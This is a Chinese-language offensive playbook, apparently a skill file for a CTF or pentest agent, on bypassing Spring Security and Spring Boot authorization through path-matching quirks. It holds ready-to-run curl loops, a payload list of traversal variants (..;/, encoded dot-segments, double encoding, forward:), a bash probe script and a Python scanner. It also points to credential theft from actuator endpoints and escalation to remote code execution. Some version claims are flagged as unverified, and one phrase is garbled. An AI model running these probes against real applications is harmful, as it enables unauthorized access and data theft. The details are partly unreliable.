---
title: Spring Security 路径匹配绕过
categories: ["web"]
topics: ["Spring Security", "AntPathMatcher", "PathPatternParser", "URL 规范化", "FilterChain 规则错配"]
signals: ["spring", "security", "permitAll", "PathPattern", "jsessionid"]
load_when: 目标为 Spring Boot / Spring Security 应用，出现 401/403 但静态资源或 actuator 可访问，需要绕开鉴权路径规则
---

# Spring Security 路径匹配绕过

> **适用版本**：Spring Security 5.x / 6.x（Spring Boot 2.x / 3.x）。5.3 起 `PathPatternParser` 成为 WebFlux 默认、6.0 起成为 MVC 默认（需核实具体小版本行为差异）。
> **最后更新**：2026-12-06
> **覆盖**：`AntPathMatcher` 与 `PathPatternParser` 语义差异、矩阵变量 `;jsessionid`、多重斜杠、编码点段 `%2e%2e`、`..;/`、尾部斜杠、forward/include、大小写与 URL 解码顺序、permitAll 与 FilterChain 错配、静态资源规则滥用。
> **参考**：Spring Security 官方 `RequestMatcher` 文档、Spring Framework `UrlPathHelper` 源码、CVE-2016-5007 / CVE-2023-20860 相关公告。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：访问 `/admin` 返回 401/403，但 `/css/app.css`、`/actuator/health`、`/error` 返回 200。这说明存在 `permitAll()` 白名单，绕过目标就是让受限路径"看起来像"白名单路径。

第二信号：响应头含 `X-Application-Context`、错误页为 Whitelabel Error Page、`/actuator` 可枚举，说明是 Spring Boot 单体，FilterChain 通常在 `SecurityFilterChain` 或旧版 `WebSecurityConfigurerAdapter` 中配置。

第三信号：路由大小写敏感度、尾部斜杠行为不一致（`/ADMIN` 403 而 `/admin/` 200 或反之），说明语义解析层与匹配层不一致，存在可利用缝隙。

5 分钟 bash 命令清单：

```bash
# 1. 指纹：确认 Spring 与 Security 版本线索
curl -sI http://target/ | grep -iE 'x-application-context|server|set-cookie'
curl -s http://target/actuator | head -50
curl -s http://target/actuator/env | head -80      # 可能泄露 spring.security 配置

# 2. 白名单探测：找出不需要认证的路径
for p in / /css/ /js/ /images/ /webjars/ /error /favicon.ico /actuator/health /login /oauth2/ /swagger-ui/; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "http://target$p")
  echo "$code  $p"
done

# 3. 目标路径确认受限
for p in /admin /api/user /actuator/env; do
  echo "$(curl -s -o /dev/null -w '%{http_code}' http://target$p)  $p"
done

# 4. 变体批量对比（见下节）
```

| 现象 | 推断 |
|---|---|
| 静态资源 200、业务路径 401 | 存在 `antMatchers("/css/**").permitAll()` 类白名单 |
| `/admin/` 与 `/admin` 状态码不同 | 尾部斜杠语义差异（`AntPathMatcher` 默认不做尾斜杠归一） |
| `/admin;x=y` 返回 200 或进入业务逻辑 | 矩阵变量未被剥离即参与匹配 |
| `//admin` 返回 200 | 多斜杠未被归一化，或防火墙层归一而应用层不归一 |
| `/admin%2f..;/` 类请求 500 | 路径穿越在后端解析（Tomcat/Spring）发生 |
| 401 来自网关、403 来自应用 | 双层鉴权，绕过需同时对齐两层语义 |
| `/actuator` 全开放 | management 端口与主端口未隔离，直接找 env/heapdump |

## 核心知识点

### AntPathMatcher 与 PathPatternParser 的语义差异

`AntPathMatcher`（旧）基于字符串切分，`**` 可跨多段，`*` 单段内匹配，对尾部 `/`、连续 `/`、`;` 参数的处理依赖 `UrlPathHelper` 配置。`PathPatternParser`（新，Spring 5.3+ WebFlux、6.0+ MVC 默认）在启动时把模式编译成段序列，**先对请求路径做解码与分段**，再逐段匹配，行为更"规整"但也引入了新的差异点：

- `PathPatternParser` 默认 **拒绝** 在模式中出现 `**` 与其它字符混排（如 `/a/**/b` 可用，但 `/a**` 不允许）。
- 请求侧的 `%2e%2e`、`;` 参数由 `PathContainer` 解析，是否剥离取决于 `UrlPathHelper.removeSemicolonContent`（MVC 默认 true）与 `shouldRemoveSemicolonContent` 覆盖。
- 二者对 `/admin/` 与 `/admin` 的等价性、对 `//` 的折叠行为并不一致，这是多数绕过题的根因。

**关键判断**：先确定目标用的是哪套匹配器。Spring Boot 2.6+ 可配置 `spring.mvc.pathmatch.matching-strategy=path_pattern_parser|ant_path_matcher`；未配置时 2.6+ 默认 `path_pattern_parser`，2.5 及以前默认 `ant_path_matcher`。

### 矩阵变量与 `;jsessionid`

Tomcat 支持 `;` 后的路径参数（matrix variable），`/admin;a=1` 在应用层等价于 `/admin`，但防火墙/WAF 或某些 `RequestMatcher` 会把 `/admin;a=1` 当作不同路径。经典利用：

```bash
curl -s -o /dev/null -w '%{http_code}\n' 'http://target/admin;x=1'
curl -s -o /dev/null -w '%{http_code}\n' 'http://target/css/..;/admin'
```

`..;/admin` 是其中最有价值的形态：Tomcat 在分发前会把 `..;` 视作特殊段并回退一级，最终落到 `/admin`，而 Spring Security 的匹配发生在更早层，看到的是 `/css/..;/admin`，命中 `/css/**` 白名单。**该技巧在 Tomcat + Spring Security 组合下已验证可用（前提是半成品 `removeSemicolonContent=false` 或 WAF 层先归一）。**

### 多重斜杠 `//` 与点段编码

```bash
curl -s -o /dev/null -w '%{http_code}\n' 'http://target//admin'
curl -s -o /dev/null -w '%{http_code}\n' 'http://target/./admin'
curl -s -o /dev/null -w '%{http_code}\n' 'http://target/%2e/admin'
curl -s -o /dev/null -w '%{http_code}\n' 'http://target/%2e%2e/admin'
```

要点：**先解码再匹配，还是先匹配再解码**。若 Security 的 `FilterInvocation` 直接用 `request.getServletPath()`（已解码），则 `%2e%2e` 会在匹配前被折叠；若中间件先归一化再转发，则可能产生二次解码（double decode），把 `%252e%252e` 变成 `%2e%2e` 再变成 `..`。

### 尾部斜杠与大小写

- `AntPathMatcher` 的 `useSuffixPatternMatch` / `trailingSlashMatch` 在 Spring 6.0 被移除，5.3 起默认关闭 suffix pattern，但 `trailingSlashMatch` 仍可开启并导致 `/admin` 与 `/admin/` 路由到同一 handler。
- 大小写：Spring Security 的 matcher 默认 **大小写敏感**，但 Tomcat 的 `caseSensitive` 与部分后端（如 H2 console）不敏感。`/ADMIN` 若 200 而 `/admin` 401，说明匹配器与路由层不一致。

### permitAll 与 FilterChain 规则错配

常见错误配置：

1. `antMatchers("/api/**").authenticated()` 写在 `antMatchers("/**").permitAll()` **之后** —— 规则按声明顺序取首个匹配，后面的永不生效。
2. 多份 `SecurityFilterChain` 未用 `securityMatcher` 限定范围，导致 `@Order` 高的链吞掉所有请求。
3. 静态资源白名单写成 `antMatchers("/**/*.css", "/**/*.js")`，而攻击者用 `/admin/..%2fapp.css` 或 `/admin;.css` 让受限路径以 `.css` 结尾。
4. `requestMatchers("/public/**").permitAll()` 与 `@RequestMapping("/public/{id}")` 中的 `{id}` 允许 `..`，导致模板/文件读取穿越。

### 静态资源放行规则被利用

Spring Boot 默认放行 `/webjars/**`、`/css/**`、`/js/**`、`/images/**`、`/favicon.ico`、`/error`。利用方向：

- `/error` 放行 → 结合 `ErrorController` 的 `path` 参数做 SSRF/信息泄露。
- `/webjars/**` 若映射到文件系统并允许 `..`，可读任意文件（需实测目标 `ResourceHttpRequestHandler` 配置）。
- `/actuator/**` 放行 → `env`/`heapdump`/`mappings`/`configprops` 直接给凭据与路由全表。

## 攻击链与解题流程

### Step 1 确认匹配器与框架版本

**目的**：决定后续变体集合，避免盲打。
**命令**：

```bash
curl -s http://target/actuator/env | python3 -c 'import sys,json;d=json.load(sys.stdin);[print(k) for k in d.get("propertySources",[])[0]["properties"] if "pathmatch" in k]'
curl -sI http://target/ | grep -i server
# 无 actuator 时靠行为判定
for p in /admin /admin/ /ADMIN; do echo "$(curl -s -o /dev/null -w '%{http_code}' http://target$p) $p"; done
```

**前提**：至少有一个已知受限路径与一个已知放行路径。
**失败分支**：若全部返回 302 到 `/login`，说明表单登录未带 `Accept` 头，加 `-H 'Accept: application/json'` 可区分 401/302，再继续。

### Step 2 枚举有效白名单前缀

**目的**：找到可作为"跳板"的放行前缀。
**命令**：

```bash
for p in /css/ /js/ /images/ /webjars/ /error /favicon.ico /actuator/health /swagger-ui/index.html /v3/api-docs; do
  echo "$(curl -s -o /dev/null -w '%{http_code}' http://target$p)  $p"
done
```

**前提**：白名单前缀对应的目录真实存在或至少被 matcher 命中（matcher 不看文件是否存在）。
**失败分支**：全部 401 说明白名单极窄或走网关鉴权，转向 Step 5 的 forward/include 方向。

### Step 3 构造穿越形态命中白名单

**目的**：让受限路径在匹配阶段呈现为白名单路径，在分发阶段还原成受限路径。
**命令**：

```bash
BASE=http://target
for v in \
  '/css/../admin' \
  '/css/..;/admin' \
  '/css/%2e%2e/admin' \
  '/css/%2e%2e%2fadmin' \
  '/css/..%2fadmin' \
  '/css/;/../admin' \
  '/css/admin/..;/..;/admin' \
  '/;/admin' \
  '/admin;' \
  '/admin%3b' \
  '//admin' \
  '/./admin' \
  '/admin/' \
  '/ADMIN' ; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "$BASE$v")
  echo "$code  $v"
done
```

**前提**：Step 2 已确认至少一个白名单前缀。
**失败分支**：
- 全部 404 → 目标用 `PathPatternParser` 且严格剥离，改试双编码 `%252e%252e`。
- 出现 400 → 容器拒绝非法 URI，改用 `--path-as-is` 并确认 curl 未自行归一化（**必须加 `--path-as-is`**，否则 curl 会先折叠 `../`）。

### Step 4 校验是否真正进入业务逻辑

**目的**：区分"绕过鉴权但 404"与"绕过鉴权且执行"。
**命令**：

```bash
curl -s --path-as-is -i 'http://target/css/..;/admin' | head -40
curl -s --path-as-is 'http://target/css/..;/actuator/env' -o /tmp/env.json && head -c 400 /tmp/env.json
```

**前提**：Step 3 出现 200。
**失败分支**：200 但返回 Whitelabel 错误页，说明仅静态处理器命中，考虑 Step 5。

### Step 5 forward/include 与错误页链

**目的**：利用 `RequestDispatcher.forward` 不经过 Security 过滤器链（默认 `shouldFilterAllDispatcherTypes` 在 5.x 为 false，6.x 改为 true，需核实）的特性。
**命令**：

```bash
# 若存在可控制 forward 目标的点（如 /error?path=、模板 include 参数）
curl -s 'http://target/error?path=/admin'
curl -s 'http://target/login?error=/admin'
# Spring 5.x 中 forward 默认不被过滤
curl -s --path-as-is 'http://target/public/forward:/admin'
```

**前提**：存在可控 forward 目标或错误处理链。
**失败分支**：6.x 默认过滤所有 dispatcher type，此路不通，回退 Step 3 并考虑 CVE-2023-20860（`**` 与 `{*path}` 组合导致的 `AuthorizationFilter` 绕过，影响 6.0.0–6.0.7，需核实）。

## 常见变体与绕过

| 变体 | 说明 | 状态 |
|---|---|---|
| `;jsessionid=x` | 矩阵参数，Tomcat 保留语义 | 已验证（Tomcat 9 + Security 5.7） |
| `..;/` | 段回退，Tomcat 分发前处理 | 已验证 |
| `//` | 多斜杠，容器可能折叠 | 需实测 |
| `%2e%2e` / `%2e%2e%2f` | 解码顺序差异 | 需实测 |
| `%252e%252e` | 双编码，需二次解码点 | 需实测 |
| 尾部 `/` | `trailingSlashMatch` | 需实测（5.3+ 默认关） |
| `/ADMIN` | 大小写敏感性不一致 | 需实测 |
| `forward:` / `include:` | DispatcherType 过滤缺失 | 需实测（5.x 更可能） |
| `.css` 后缀 | suffix pattern / 白名单后缀规则 | 需实测 |
| `/**` 与 `{*path}` | CVE-2023-20860 | 需核实版本 |

补充说明：

- `AntPathMatcher` 下 `/a/**` 会匹配 `/a`（`**` 可匹配零段），因此 `antMatchers("/admin/**").hasRole(...)` 实际也保护 `/admin`；但若写成 `antMatchers("/admin/*")`，则多段路径完全不受保护 —— 这是最常见的配置漏洞。
- WebFlux 下 `PathPatternParser` 对 `%2F` 的处理与 MVC 不同，`%2F` 不会被解码成 `/` 参与分段（仅 `%25` 等被解），因此 WebFlux 应用的 `%2f` 绕过基本无效，需转向 `..;` 之外的形态。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|---|---|---|
| curl | ≥ 7.64（需 `--path-as-is`） | 精确发送未归一化请求 |
| ffuf | ≥ 2.1 | 路径变体批量爆破 |
| Burp Suite | 2023.x+ | 关闭"自动归一化"以保留原始路径 |
| nuclei | ≥ 3.x | 模板化检测已知 CVE |
| python3 | ≥ 3.8 | 变体生成与差异比对 |

### 模板一：路径变体批量探测（bash）

```bash
#!/usr/bin/env bash
# 用法: ./probe.sh http://target /admin
TARGET="${1:?target}"; RESTRICTED="${2:?path}"
PREFIXES=(/css /js /images /webjars /error /favicon.ico /actuator)
SUFFIXES=("" "/" ";x=1" "%3b" "?a=1")

code() { curl -s -o /dev/null -w '%{http_code}' --path-as-is -m 8 "$1"; }

echo "== baseline =="
echo "$(code "$TARGET$RESTRICTED")  $RESTRICTED (应受限)"
for p in "${PREFIXES[@]}"; do echo "$(code "$TARGET$p/")  $p/ (应放行)"; done

echo "== variants =="
for p in "${PREFIXES[@]}"; do
  for v in "$p/..$RESTRICTED" "$p/..;$RESTRICTED" "$p/%2e%2e$RESTRICTED" \
           "$p/%252e%252e$RESTRICTED" "$p/..%2f${RESTRICTED#/}"; do
    echo "$(code "$TARGET$v")  $v"
  done
done
for v in "//${RESTRICTED#/}" "/.${RESTRICTED}" "${RESTRICTED}/" "${RESTRICTED};x=1" \
         "${RESTRICTED%?}$(echo "${RESTRICTED: -1}" | tr 'a-z' 'A-Z')"; do
  echo "$(code "$TARGET$v")  $v"
done
```

### 模板二：Python 差异比对器

```python
#!/usr/bin/env python3
"""对同一路径的多种编码形态做状态码/长度差异比对，快速定位解析层分歧。"""
import sys, itertools, urllib.parse
import requests

TARGET = sys.argv[1].rstrip("/")
PATH   = sys.argv[2] if len(sys.argv) > 2 else "/admin"
PREFIX = sys.argv[3] if len(sys.argv) > 3 else "/css"

def probe(url):
    try:
        r = requests.get(url, allow_redirects=False, timeout=8)
        return r.status_code, len(r.content), r.url
    except Exception as e:
        return "ERR", str(e)[:40], url

variants = {
    "raw":            f"{PREFIX}/..{PATH}",
    "semicolon":      f"{PREFIX}/..;{PATH}",
    "enc_dot":        f"{PREFIX}/%2e%2e{PATH}",
    "enc_dot_slash":  f"{PREFIX}/%2e%2e%2f{PATH.lstrip('/')}",
    "double_enc":     f"{PREFIX}/%252e%252e{PATH}",
    "backslash":      f"{PREFIX}\\..{PATH}",
    "empty_prefix":   f"/..{PATH}",
    "trailing_slash": f"{PATH}/",
}

base = probe(TARGET + PATH)
print(f"baseline {base[0]} len={base[1]} {PATH}")
for name, p in variants.items():
    s, l, u = probe(TARGET + p)
    flag = "  <== 疑似绕过" if s == 200 and base[0] in (401, 403) else ""
    print(f"{s:>4} len={str(l):<6} {name:<15} {p}{flag}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| curl 自动折叠 `../` | 所有变体都返回 baseline 状态码 | 必须加 `--path-as-is`，用 `curl -v` 看实际 request line |
| Burp 自动归一化 | 重放请求路径被改写 | Proxy → Options 关闭 "Normalize path"，对比原始报文 |
| 只看状态码不看响应体 | 200 但为 Whitelabel 错误页，误判成功 | `curl -s ... \| grep -i 'Whitelabel\|status=40'` |
| 忽视网关与应用双层匹配 | 应用层绕过后仍 403 | 对比 `Server` 头与错误页风格，分别打网关路径与应用路径 |
| `PathPatternParser` 下沿用 `antMatcher` 经验 | `%2f`、`../` 变体全灭 | 用 `/admin` 与 `/admin/` 行为差异判定匹配器类型 |
| 假设 `**` 匹配零段 | `antMatchers("/a/**")` 漏保护 `/a` 的判断出错 | 本地起同版本 Spring 写单测验证 `AntPathMatcher.match("/a/**","/a")` |
| 未确认 `trailingSlashMatch` | 5.2 环境上尾斜杠可用，5.3+ 失效 | 查 `WebMvcConfigurer#configurePathMatch` 是否显式开启 |
| 忽略 `;` 的编码形态 | `%3b` 与 `;` 行为不同 | 分别发送 `;x=1` 与 `%3bx=1`，观察是否 400 |

## 进阶方向

- **CVE-2023-20860 / CVE-2023-34034**：`**` 与 `{*path}` 在 `PathPatternParser` 下的匹配歧义，导致 `AuthorizationFilter` 与路由层看到不同路径。影响 6.0.0–6.0.7 / 5.8.0–5.8.5（**需核实**具体修复版本）。
- **CVE-2021-22112**：SERVLET 与 REACTIVE 混用导致的安全上下文丢失。
- **Reactive 栈**：WebFlux 的 `ServerWebExchange.getPath()` 与 `PathPattern` 组合，`%2F` 处理差异明显。
- **多 FilterChain 交互**：`@Order` 与 `securityMatcher` 不匹配时，前一条链的 `permitAll` 会覆盖后一条链的规则；用 `/actuator/mappings` 或调试日志确认链顺序。
- **与反向代理的语义差**：Nginx `merge_slashes`、`proxy_pass` 是否带 URI 决定归一化发生在哪一层，这是"应用层看着正常但网关层已变形"的常见来源。
- **Actuator 联动**：路径绕过拿到的 `/actuator/env` 常含 `spring.datasource.password`、`management.endpoints.web.base-path`，可直接转为 RCE（`/actuator/jolokia` + Logback JNDI）。

## 参考来源

1. Spring Security Reference — Request Matching — https://docs.spring.io/spring-security/reference/servlet/authorization/authorize-http-requests.html（访问于 2026-12-06）
2. Spring Framework — PathPattern Javadoc — https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/web/util/pattern/PathPattern.html（访问于 2026-12-06）
3. Spring Framework — AntPathMatcher Javadoc — https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/util/AntPathMatcher.html（访问于 2026-12-06）
4. Spring Boot — Spring MVC Path Matching 配置 — https://docs.spring.io/spring-boot/docs/current/reference/html/web.html（访问于 2026-12-06）
5. CVE-2023-20860 — Spring Security Authorization Bypass — https://spring.io/security/cve-2023-20860（访问于 2026-12-06）
6. CVE-2016-5007 — Spring Security / Spring Framework Path Matching — https://nvd.nist.gov/vuln/detail/CVE-2016-5007（访问于 2026-12-06）
7. Tomcat — URI 路径参数与规范化 — https://tomcat.apache.org/tomcat-9.0-doc/config/system-properties.html（访问于 2026-12-06）
8. PortSwigger — Bypassing access controls via URL matching — https://portswigger.net/web-security/access-control（访问于 2026-12-06）
9. OWASP — Path Traversal — https://owasp.org/www-community/attacks/Path_Traversal（访问于 2026-12-06）
